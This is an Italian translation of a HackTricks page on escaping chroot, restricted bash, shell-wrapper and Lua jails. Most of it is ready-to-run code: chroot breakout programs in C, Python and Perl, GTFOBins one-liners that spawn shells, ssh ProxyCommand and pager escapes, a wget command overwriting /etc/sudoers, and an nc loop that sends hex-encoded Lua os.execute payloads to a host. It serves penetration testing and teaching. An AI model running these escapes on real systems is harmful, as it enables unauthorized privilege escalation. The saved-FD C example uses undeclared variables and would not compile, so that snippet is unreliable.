# <span class="translation-source-anchor" id="escape-da-jail"></span><span class="translation-source-anchor" id="escaping-from-jails"></span>Evasione dalle jail

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**Cerca in** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **se puoi eseguire un qualsiasi binario con la proprietà "Shell"**

## <span class="translation-source-anchor" id="escape-da-chroot"></span><span class="translation-source-anchor" id="chroot-escapes"></span>Evasioni da chroot

Da [Wikipedia](https://en.wikipedia.org/wiki/Chroot#Limitations): il meccanismo chroot **non è progettato per difendersi** da manomissioni intenzionali da parte di **utenti** **privilegiati** (**root**). Nella maggior parte dei sistemi, i contesti chroot non si concatenano correttamente e i programmi in chroot **con privilegi sufficienti possono eseguire un secondo chroot per evadere**.\
Di solito, per evadere è necessario essere root all'interno del chroot.<sup>[[4]](#references)</sup>

> [!TIP]
> Lo **strumento** [**chw00t**](https://github.com/earthquake/chw00t) è stato creato per sfruttare i seguenti scenari ed evadere da `chroot`.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + directory corrente

> [!WARNING]
> Se sei **root** all'interno di un chroot, **puoi evadere** creando **un altro chroot**. Questo perché due chroot non possono coesistere (in Linux): quindi, se crei una cartella e poi **crei un nuovo chroot** in quella cartella, trovandoti **al suo esterno**, ti ritroverai **fuori dal nuovo chroot** e quindi nel file system.
>
> Questo accade perché di solito chroot NON sposta la directory di lavoro in quella indicata, quindi puoi creare un chroot ma trovarti al suo esterno.<sup>[[4]](#references)[[5]](#references)</sup>

Di solito all'interno di una jail chroot non troverai il binario `chroot`, ma **puoi compilare, caricare ed eseguire** un binario:

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + FD salvato

> [!WARNING]
> È simile al caso precedente, ma in questo caso l'**attaccante salva un descrittore di file della directory corrente** e poi **crea il chroot in una nuova cartella**. Infine, poiché ha **accesso** a quel **FD** **all'esterno** del chroot, vi accede ed **evade**.<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + Fork + UDS (socket di dominio Unix)

> [!WARNING]
> Gli FD possono essere passati tramite socket di dominio Unix, quindi:
>
> - Crea un processo figlio (fork)
> - Crea un UDS per consentire al processo padre e a quello figlio di comunicare
> - Eseguire chroot in un processo figlio in una cartella diversa
> - Nel processo padre, creare un FD di una cartella che si trovi al di fuori del chroot del nuovo processo figlio
> - Passare tale FD al processo figlio tramite UDS
> - Il processo figlio esegue chdir su tale FD e, poiché si trova al di fuori del suo chroot, può evadere dalla jail.<sup>[[5]](#references)[[6]](#references)</sup>

### Root + Mount

> [!WARNING]
>
> - Montare il dispositivo root (/) in una directory all'interno del chroot
> - Eseguire chroot in quella directory
>
> Questo è possibile in Linux.<sup>[[5]](#references)</sup>

### Root + /proc

> [!WARNING]
>
> - Montare procfs in una directory all'interno del chroot (se non è già montato)
> - Cercare un PID con una voce root/cwd diversa, ad esempio: /proc/1/root
> - Eseguire chroot su quella voce.<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### Root(?) + Fork

> [!WARNING]
>
> - Creare un fork (processo figlio), eseguire chroot in una cartella diversa e più profonda nel FS e impostarla come directory corrente
> - Dal processo padre, spostare la cartella in cui si trova il processo figlio in una cartella precedente al chroot del processo figlio
> - Questo processo figlio si ritroverà al di fuori del chroot.<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - La possibilità per un processo di collegarsi con `ptrace` dipende dalle credenziali, dalle capability e dai moduli di sicurezza abilitati, come Yama; pertanto, il debugging tra processi dello stesso utente può essere limitato dai criteri di sistema.<sup>[[8]](#references)</sup>
> - Se il collegamento è consentito, è possibile usare ptrace per accedere a un processo ed eseguire al suo interno uno shellcode ([vedi questo esempio](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)).<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Jail Bash

### <span class="translation-source-anchor" id="enumeration"></span>Ricognizione

Ottenere informazioni sulla jail:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="modifica-path"></span><span class="translation-source-anchor" id="modify-path"></span>Modificare PATH

Verificare se è possibile modificare la variabile d'ambiente PATH.<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="utilizzo-di-vim"></span><span class="translation-source-anchor" id="using-vim"></span>Uso di vim

Se Vim è disponibile, imposta la sua opzione `shell` su una shell che puoi eseguire e invoca `:shell`.<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-e-visualizzatori-della-guida"></span><span class="translation-source-anchor" id="pagers-and-help-viewers"></span>Pager e visualizzatori della guida

Molti ambienti con restrizioni lasciano comunque disponibili **pager** o **visualizzatori della guida** . Di solito è più facile abusare di questi strumenti che tentare di ricostruire `PATH`.

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

Se `git` è disponibile, la sua opzione `--paginate` invia l'output a `less` o a `$PAGER`, utile quando è possibile evadere dal pager.<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="one-liner-comuni-di-gtfobins"></span><span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>Comandi su una riga comuni di GTFOBins

Una volta individuati i binari accessibili, prova prima i metodi più ovvi per avviare una shell:

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

Se puoi solo **iniettare argomenti** in un comando consentito (anziché eseguirlo liberamente), consulta anche **GTFOArgs**.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="crea-script"></span><span class="translation-source-anchor" id="create-script"></span>Crea uno script

Verifica se puoi creare un file eseguibile il cui contenuto sia _/bin/bash_

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="ottenere-bash-da-ssh"></span><span class="translation-source-anchor" id="get-bash-from-ssh"></span>Ottieni Bash tramite SSH

Se accedi tramite SSH, spesso puoi chiedere al server di eseguire un **programma diverso** invece della shell di accesso con restrizioni.<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

Se `ssh` è uno dei pochi binari consentiti localmente, ricorda che si può abusare anche di esso come **GTFOBin**; le opzioni `LocalCommand` e `ProxyCommand` eseguono comandi ausiliari configurati localmente.<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>Dichiara

In Bash, un nameref reindirizza le assegnazioni a un'altra variabile, mentre aggiungere un elemento a `BASH_CMDS` inserisce quel comando nella tabella hash interna dei comandi di Bash.<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

L'opzione `-O` di Wget scrive il contenuto scaricato nel file di output specificato; se il percorso è scrivibile, può sovrascrivere un file come `/etc/sudoers`.<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="wrapper-di-shell-restricted-git-shell-rssh-lshell"></span><span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>Wrapper di shell con restrizioni (`git-shell`, `rssh`, `lshell`)

In alcuni ambienti non si accede a una semplice `rbash`, ma a **wrapper** come `git-shell`, `rssh` o `lshell`:

- `git-shell` accetta solo comandi Git lato server e quelli presenti in `~/git-shell-commands/`. Se la directory esiste, esegui `help` per elencare le azioni personalizzate consentite. Se puoi **scrivere** in quella directory, qualsiasi eseguibile inserito al suo interno diventa accessibile.<sup>[[3]](#references)</sup>
- `rssh` / `lshell` consentono comunemente solo operazioni con `scp`, `sftp`, `rsync` o in stile Git. In questi casi, concentrati prima sulle **possibilità di scrittura dei file** : carica `authorized_keys`, un file di avvio della shell o uno script ausiliario in un percorso scrivibile, quindi riconnettiti con `ssh -t ...`.
- Se il wrapper filtra solo la riga di comando, elenca i binari accessibili e poi passa a **GTFOBins / GTFOArgs**.

### <span class="translation-source-anchor" id="other-tricks"></span>Altri trucchi

Consulta anche:

- [**Fireshell Security - Tecniche di evasione dalla shell Linux con restrizioni**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS - Evasione dalle shell Linux con restrizioni**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**Potrebbe interessarti anche la pagina:**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Jail Python

Trucchi per evadere dalle jail Python nella pagina seguente:


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Jail Lua

In questa pagina puoi trovare le funzioni globali a cui hai accesso all'interno di Lua: [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

Le funzioni standard `load`, `string.char` e `os.execute` possono creare ed eseguire questo chunk quando sono disponibili.<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

È possibile recuperare una funzione di tabella anche con `rawget` anziché con la sintassi a punti.<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

Usa `pairs` per enumerare una tabella di libreria.<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

L'ordine in cui `pairs` enumera gli indici della tabella non è specificato, quindi non fare affidamento sul fatto che una determinata funzione compaia per prima. Se devi eseguire una funzione specifica, puoi effettuare un attacco di forza bruta caricando diversi ambienti Lua e chiamando la prima funzione della libreria.<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**Aprire una shell Lua interattiva**: se ti trovi in una shell Lua limitata, puoi aprirne una nuova (e, si spera, senza restrizioni) chiamando `debug.debug()`, che avvia una modalità interattiva.<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Chw00t: come evadere da diverse soluzioni chroot (Bucsay Balazs, intervento e diapositive di DeepSec)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [Manuale di riferimento di GNU Bash – La shell con restrizioni](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) – pagina del manuale di Linux](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t – strumento per evadere da chroot](https://github.com/earthquake/chw00t)
- [6] [unix(7) – pagina del manuale di Linux](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) – pagina del manuale di Linux](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) – pagina del manuale di Linux](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell – documentazione di Vim](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Comandi integrati di Bash – Manuale di riferimento di GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Variabili di Bash – Manuale di riferimento di GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [Manuale di GNU Wget](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – pagina del manuale di OpenBSD](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – pagina del manuale di OpenBSD](https://man.openbsd.org/ssh_config)
- [16] [Manuale di riferimento di Lua 5.4](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs: elenco dei vettori di sfruttamento dell’iniezione di argomenti](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
